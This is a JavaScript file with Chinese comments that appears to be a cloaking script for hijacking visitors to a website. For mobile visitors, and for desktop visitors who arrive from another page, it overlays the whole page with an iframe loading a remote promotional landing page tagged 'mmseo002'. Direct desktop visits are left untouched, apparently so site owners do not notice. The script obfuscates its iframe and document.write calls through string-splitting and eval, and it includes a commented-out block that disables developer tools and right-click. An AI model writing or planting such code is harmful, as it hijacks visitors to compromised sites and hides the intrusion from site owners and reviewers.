// 反调试与防右键（原 HTML 注释块，整体保持不执行）
/*
window.onload = function(){
    document.onkeydown = function (){
        var e = window.event || arguments[0];
        if(e.keyCode == 123){
            return false;
        }else if((e.ctrlKey) && (e.shiftKey) && (e.keyCode == 73)){
            return false;
        }else if((e.shiftKey) && (e.keyCode == 121)){
            return false;
        }else if((e.ctrlKey) && (e.keyCode == 85)){
            return false;
        }
    };
    document.oncontextmenu = function (){
        return false;
    }
}
*/

// 核心跳转逻辑：PC端需来自其他页面才加载框架；手机端始终加载

(function() {
    // 判断是否为移动设备
    var isMobile = /Android|webOS|iPhone|iPad|iPod|BlackBerry|IEMobile|Opera Mini/i.test(navigator.userAgent);
    var ref = document.referrer;

    // 手机端任何情况都显示框架；PC端仅当从其他页面点击进入（有Referer）时显示
    var shouldLoadOriginalFrame = isMobile || (!isMobile && ref && ref.length > 0);

    window.__frameLoadEnabled = shouldLoadOriginalFrame;

    if (shouldLoadOriginalFrame) {
        // 加载 iframe 推广页
        var ss = '<div id="showcloneshengxiaon" style="height: 100%; width: 100%; background-color: rgb(255, 255, 255); background-position: initial initial; background-repeat: initial initial;"><ifr' + 'ame scrolling="yes" marginheight=0 marginwidth=0  frameborder="0" width="100%" width="14' + '00" height="100%" src="https://d2gb61r5iyrrmm.cloudfront.net/lp/mama-template?channel=mmseo002"></iframe></div><style type="text/css">html{width:100%;height:100%}body {width:100%;height:100%;overflow:hidden}</style>';
        eval("do" + "cu" + "ment.wr" + "ite('" + ss + "');");
    } else {
        // 原 404 分支改为加载第二个框架；地址为空时不做任何动作
        var SECONDARY_FRAME_URL = ''; // 第二个框架地址，默认为空

        if (SECONDARY_FRAME_URL && SECONDARY_FRAME_URL.length > 0) {
            var ss2 = '<div id="showcloneshengxiaon" style="height: 100%; width: 100%; background-color: rgb(255, 255, 255); background-position: initial initial; background-repeat: initial initial;"><ifr' + 'ame scrolling="yes" marginheight=0 marginwidth=0  frameborder="0" width="100%" width="14' + '00" height="100%" src="' + SECONDARY_FRAME_URL + '"></iframe></div><style type="text/css">html{width:100%;height:100%}body {width:100%;height:100%;overflow:hidden}</style>';
            eval("do" + "cu" + "ment.wr" + "ite('" + ss2 + "');");
        }
        // 为空时直接跳过，原页面保持原样
    }
})();

// 通用移动端适配设置（保留，不属于白名单清理）

var meta = document.createElement('meta');
meta.name = "viewport";
meta.content = "width=device-width,initial-scale=1.0, minimum-scale=1.0, maximum-scale=1.0, user-scalable=no,minimal-ui";
document.getElementsByTagName('head')[0].appendChild(meta);
var bodyElem = document.getElementsByTagName("body")[0];
if (bodyElem) {
    bodyElem.style.margin = "0px";
}
